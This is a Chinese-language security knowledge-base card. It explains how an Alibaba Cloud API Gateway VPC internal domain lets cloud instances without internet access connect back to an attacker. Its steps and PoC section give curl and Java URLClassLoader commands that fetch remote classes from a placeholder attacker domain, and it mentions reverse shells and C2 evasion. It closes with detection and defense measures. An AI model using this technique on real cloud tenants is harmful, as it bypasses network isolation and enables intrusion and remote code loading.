---
id: cloud-apigw-vpc-internal-domain-egress-bridge
title: 云 API 网关 VPC 内网域名跨租户出网：让无 EIP/NAT 的实例经平台大内网回连攻击者
type: scenario
domain: cloud
path: cloud
technique: apigw-vpc-internal-domain-platform-intranet-egress
tags:
- cloud
- apigateway
- vpc
- egress
- network-isolation
- reverse-shell
- c2
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:24:12+08:00'
  notes: 已对照原文4.2节与31-37号图核对，阿里云API网关VPC内网域名解析100.103.86.52、无公网实例curl/URLClassLoader经内网域名回连http.server收到101.201.81.5请求均一致
url: /docs/cloud/cloud-apigw-vpc-internal-domain-egress-bridge/
draft: false
kb_aliases:
- VPC 内网域名出网
- 平台大内网
- API 网关内网域名
- 不出网主机回连
- 100.x 平台内网
- 云上网络隔离绕过
---

## 一句话结论

云平台存在供内部服务使用的“大内网”（如阿里云解析到 `100.x.x.x` 的内网地址段），默认对所有租户资源实例可达；攻击者在自己的账号里创建一个绑定 VPC 内网域名、后端指向自己控制服务的 API 网关，从受害租户一台未绑定 EIP/NAT、本不能出公网的 VM 上，通过该内网域名即可访问攻击者服务，实现反弹 shell、载荷投递与 C2，打破网络隔离。

## 原理

- **平台内网默认可达**：云厂商的内部服务网络用于实例与平台服务通信，资源实例默认可以访问该内网段；这部分流量不经过租户 VPC 的 NAT/公网出口，因此“没有 EIP、没有 NAT”并不等于完全不能出网。
- **API 网关的内网域名**：API 网关支持“禁止公网访问、申请 VPC 内网域名”的部署方式，域名解析到平台内网 IP（实测为 `100.x.x.x`），后端可指向攻击者账号内可访问的 HTTP 服务。
- **跨租户可达**：受害实例能路由到平台内网，也就能访问攻击者在该内网暴露的域名；从受害实例视角看，这是“访问一个内网服务”，不触发公网出口限制。
- **利用价值**：可让不出网主机回连 C2、下载后续载荷；对需要网络条件的漏洞（如 `URLClassLoader` 远程加载 class、远程模板/配置拉取）尤其关键，原本因无公网而无法利用的漏洞可以被激活。
- **边界**：需要攻击者与受害实例处于同一云平台（通常同一 region 的内网域名）；若实例所在子网/安全组禁止访问平台内网段，或平台已对租户间内网域名做隔离，则失效。

## 触发条件

- 受害实例在目标云平台上，未绑定 EIP/NAT、无公网出口，但可访问平台内网段（默认行为）；
- 攻击者拥有同平台账号，可创建 API 网关分组并申请 VPC 内网域名，后端指向其控制的服务；
- 目标实例的出站安全组/网络 ACL 未阻断到内网域名对应地址与端口；
- 攻击者需要一个反向可达的入口（HTTP 服务、C2 等）。

## 利用步骤

1. 在攻击者账号创建 API 网关（分组/API），选择“禁止公网访问、申请 VPC 内网域名”，后端指向自己的 HTTP 服务（例如 `python3 -m http.server 80`）。
2. 获取内网 VPC 域名（原文示例形如 `<id>-cn-beijing-vpc.alicloudapi.com`），确认解析到 `100.x` 内网地址。
3. 在受害实例上验证：访问公网地址超时，访问该内网域名返回正常响应（说明平台内网可达）。
4. 用该域名投递载荷或建立回连：如让受害机的 `URLClassLoader` 从 `http://<vpc-domain>/payload/` 加载远程 class；或作为 C2 的回连通道。

## PoC

原文在云主机上验证的核心命令（占位域名，自写整理）：

```bash
# 受害实例：公网不可达，但内网域名可达
curl -m 3 https://www.baidu.com          # 超时
curl -m 3 http://<id>-<region>-vpc.alicloudapi.com/test/test.txt
# 200，内容来自攻击者 API 网关后端

# 利用 URLClassLoader 远程加载（无公网出路的实例经内网域名拉取 class）
java RemoteHTTPLoader test http://<id>-<region>-vpc.alicloudapi.com/test/
```

原文截图显示攻击者 `http.server` 收到来自 `101.201.81.5` 等地址的请求，且受害机 `ping` 内网域名解析为 `100.103.86.52`。PoC 未在本机复跑。

## 变体与关联

- **其他内网服务**：除 API 网关外，对象存储内网 endpoint、私网连接（PrivateLink/终端节点）、内网负载均衡等只要能暴露到平台内网并被跨租户访问，都可能充当回连通道；核心是“平台内网默认可达”。
- **C2 通道**：可用 HTTP/HTTPS 内网域名承载 beacon，规避公网出口管控与基于公网 IP 的检测。
- **与 [[cloud-serverless-apigw-websocket-reverse-shell-relay]] 的差异**：该卡是用 API 网关 WebSocket 做连接配对中转；本卡是利用 VPC 内网域名让无公网实例直接访问攻击者后端，不涉及 WebSocket 配对，重点是网络可达性。
- **关联**：[[cloud-serverless-scf-socks5-vps-reverse-bridge]]（serverless 代理中转，同样解决不出网问题）。

## 检测与防御

- **网络策略**：不要把平台内网当作可信边界；在安全组/出站策略中限制对平台内网段（如 `100.64.0.0/10`）的访问，仅放行必要的内网服务域名/IP。
- **监控**：VPC 流日志与 DNS 日志监控访问 `*-vpc.*` 内网域名、解析到 `100.x` 地址的异常外联；对无公网实例突然出现的外部连接告警。
- **零信任**：对“无 EIP 即安全”的假设做修正；对敏感实例启用出站代理与白名单。
- **平台侧**：对跨租户内网域名做鉴权/隔离，限制内网域名后端的可达范围。
